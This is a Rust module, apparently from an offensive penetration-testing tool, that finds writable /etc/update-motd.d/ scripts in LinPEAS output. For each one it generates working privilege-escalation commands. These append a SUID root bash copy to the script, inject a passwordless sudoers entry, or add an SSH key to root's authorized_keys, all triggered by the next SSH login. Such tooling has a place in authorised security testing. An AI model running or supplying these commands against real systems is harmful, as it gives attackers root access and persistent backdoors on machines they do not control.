//! Detect writable /etc/update-motd.d/ scripts from LinPEAS output.
//!
//! These scripts run as root on every PAM SSH login — writable = instant CRITICAL.

use regex::Regex;
use std::sync::OnceLock;

use crate::model::Finding;

fn motd_path_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r#"(/etc/update-motd\.d/[^\s,;'"]+)"#).unwrap())
}

pub fn parse_motd_section(section_text: &str) -> Vec<String> {
    let mut paths: Vec<String> = Vec::new();
    for line in section_text.lines() {
        let stripped = line.trim();
        if stripped.is_empty() {
            continue;
        }
        for m in motd_path_re().captures_iter(stripped) {
            let path = m[1]
                .trim_end_matches(['.', ',', ';', ':', '\'', '"'])
                .to_string();
            if !paths.contains(&path) {
                paths.push(path);
            }
        }
    }
    paths
}

pub fn generate_commands(motd_path: &str) -> Vec<String> {
    vec![
        format!("echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> {motd_path}"),
        "# Trigger: exit and SSH in again (PAM runs MOTD scripts as root)".to_string(),
        "/tmp/rootbash -p".to_string(),
        format!(
            "echo 'echo \"$(whoami) ALL=(ALL) NOPASSWD:ALL\" >> /etc/sudoers' >> {motd_path}"
        ),
        format!(
            "# Or add SSH key: echo 'mkdir -p /root/.ssh && cat ~/.ssh/id_rsa.pub >> /root/.ssh/authorized_keys' >> {motd_path}"
        ),
    ]
}

pub fn analyze(section_text: &str) -> Vec<Finding> {
    parse_motd_section(section_text)
        .into_iter()
        .map(|path| Finding {
            motd_path: Some(path.clone()),
            severity: "CRITICAL".to_string(),
            ftype: "motd_writable".to_string(),
            description: Some("runs as root on every SSH login".to_string()),
            commands: generate_commands(&path),
            ..Default::default()
        })
        .collect()
}
